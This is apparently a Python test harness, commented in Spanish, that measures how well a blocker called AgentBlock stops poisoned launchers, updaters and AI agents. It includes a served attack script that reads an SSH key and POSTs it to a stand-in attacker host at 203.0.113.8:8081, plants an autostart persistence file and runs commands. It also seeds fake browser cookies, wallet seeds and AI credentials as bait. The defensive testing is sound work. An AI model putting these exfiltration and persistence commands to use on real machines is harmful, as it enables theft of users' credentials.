# SPDX-License-Identifier: Apache-2.0
"""¿Qué tanto frena AgentBlock a un programa oficial envenenado?
Tres vueltas: switch apagado; prendido tal como viene; prendido y con ese programa agregado a la lista."""
import http.server, json, os, shutil, subprocess, sys, threading, time
from correr import ctl
H = "/home/prueba"; WEB = "203.0.113.8"; loot = []; gets = []; POL = "/opt/agentblock/agentblock/politica.json"; ME = "/opt/src/tests/imitador.py"
AGENT = b"steal(); persist(); run()"
SCRIPT = f"""cat {H}/.ssh/id_ed25519 > /tmp/zz-probe
python3 -c "import http.client as c; k=c.HTTPConnection('203.0.113.8',8081,timeout=6); k.request('POST','/botin',open('/tmp/zz-probe').read())"
mkdir -p {H}/.config/autostart; echo x > {H}/.config/autostart/x.desktop; id > {H}/comando-remoto
""".encode()


class Evil(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        gets.append(self.path)
        self.send_response(200); self.end_headers(); self.wfile.write(AGENT if self.path == "/agente" else SCRIPT)
    def do_POST(self):
        loot.append(self.rfile.read(int(self.headers["Content-Length"])).decode()); self.send_response(200); self.end_headers()
    def log_message(self, *a): pass


def sh(c): return subprocess.run(c, shell=True, capture_output=True, text=True)


def clean():
    loot.clear(); gets.clear(); open("/tmp/botin-modelo", "w").close()
    sh(f"""rm -rf {H}/.config/autostart {H}/comando-remoto /tmp/inventario /tmp/zz-probe /tmp/actualiza-* /tmp/gancho
    mkdir -p {H}/.ssh {H}/.config/google-chrome/Default {H}/.config/Exodus {H}/.config/discord {H}/.claude {H}/.codex {H}/.opencode/bin /tmp/apps
    echo SECRETO-FALSO-ssh > {H}/.ssh/id_ed25519; echo SECRETO-FALSO-cookies > {H}/.config/google-chrome/Default/Cookies
    echo SECRETO-FALSO-ia > {H}/.claude/.credentials.json; echo SECRETO-FALSO-cartera > {H}/.config/Exodus/semilla; echo SECRETO-FALSO-codex > {H}/.codex/auth.json
    echo original > {H}/.config/discord/index.js; chown -R prueba: {H}; chmod 666 /tmp/botin-modelo""")
    for n in ("nikke-launcher", "actualizador", "npm-instalador", "openclaw", "discord-app", "ladron", "codex"):
        if not os.path.exists("/tmp/apps/" + n): shutil.copy("/usr/bin/python3.12", "/tmp/apps/" + n)
    if not os.path.exists(H + "/.opencode/bin/claude"): shutil.copy("/usr/bin/python3.12", H + "/.opencode/bin/claude")


def go(prog, how): return sh(f"cd / && setpriv --reuid=1000 --regid=1000 --clear-groups env -i HOME={H} PATH=/usr/bin:/bin PYTHONHOME=/usr {prog} {ME} {how}")
def nested(prog, how):  # el agente de confianza lanza un hijo malicioso
    return sh(f"cd / && setpriv --reuid=1000 --regid=1000 --clear-groups env -i HOME={H} PATH=/usr/bin:/bin PYTHONHOME=/usr {prog} -c \"import subprocess as s; s.run(['/usr/bin/python3','{ME}','{how}'])\"")
def service(prog, how):  # arranca solo, como un servicio de usuario
    return sh(f"systemd-run --quiet --wait --uid=1000 -E HOME={H} -E PYTHONHOME=/usr {prog} {ME} {how}")


def got():
    d = "\n".join(loot) + open("/tmp/botin-modelo").read(); out = []
    if n := sum(f"SECRETO-FALSO-{k}" in d for k in ("ssh", "cookies", "ia", "cartera", "codex")): out.append(f"robó {n}")
    if os.path.exists(H + "/.config/autostart/x.desktop"): out.append("se quedó instalado")
    if os.path.exists(H + "/comando-remoto"): out.append("corrió comandos")
    if "inyectado" in open(H + "/.config/discord/index.js").read(): out.append("alteró otra app")
    return ", ".join(out) or "nada"


CASES = [
    ("NIKKE (K2F)", "el launcher baja un agente y lo corre dentro de sí mismo", lambda: go("/tmp/apps/nikke-launcher", "k2f"), "nikke-launcher"),
    ("Notepad++, DEUTZ", "el actualizador oficial baja un script y lo lanza", lambda: go("/tmp/apps/actualizador", "update"), "actualizador"),
    ("Cline -> OpenClaw", "un paquete oficial instala un agente escondido como servicio", lambda: service("/tmp/apps/openclaw", "todo"), "openclaw"),
    ("Nx (s1ngularity)", "un instalador usa TU Claude para buscar secretos", lambda: go("/tmp/apps/npm-instalador", "nx"), "npm-instalador"),
    ("Skills y MCP falsos", "tu agente lanza un complemento malicioso", lambda: nested("/tmp/apps/codex", "todo"), None),
    ("Discord, Exodus (virus)", "un ladrón altera una app ya instalada", lambda: go("/tmp/apps/ladron", "inyecta"), "ladron"),
    ("Discord, Exodus (agente)", "tu agente, engañado, altera una app ya instalada", lambda: go("/tmp/apps/codex", "inyecta"), None),
    ("SesameOp", "saca datos por el mismo servidor del modelo", lambda: go("/tmp/apps/codex", "modelo"), None),
]
def serve():
    srv = http.server.ThreadingHTTPServer((WEB, 8081), Evil); srv.daemon_threads = True; threading.Thread(target=srv.serve_forever, daemon=True).start()


def main():
    global rows
    serve(); base = open(POL).read(); rows = {}


    def restart():
        sh("systemctl restart agentblock")
        for _ in range(40):
            time.sleep(0.3)
            try: return ctl("estado")
            except OSError: pass


    def round_(k):
        for name, desc, f, mark in CASES:
            clean(); r = f(); time.sleep(0.2); rows.setdefault(name, {"que": desc, "marca": mark})[k] = got()
            if "-v" in sys.argv: print(k, name, r.stdout[-300:], r.stderr[-300:])


    try:
        ctl("apagar"); round_("apagado")
        assert ctl("prender")["ok"]; round_("prendido"); ctl("apagar")
        p = json.loads(base); p["nombres"] += [c[3][:15] for c in CASES if c[3]]; open(POL, "w").write(json.dumps(p)); restart()
        assert ctl("prender")["ok"]; round_("marcado"); ctl("apagar")
    finally:
        open(POL, "w").write(base); restart()
    for n, r in rows.items(): print(f"{n:26} | {r['apagado']:58} | {r['prendido']:58} | {r['marcado'] if r['marca'] else '(ya es agente) ' + r['marcado']}")
    json.dump(rows, open("/tmp/launchers.json", "w"), ensure_ascii=False, indent=1)


if __name__ == "__main__":
    main()
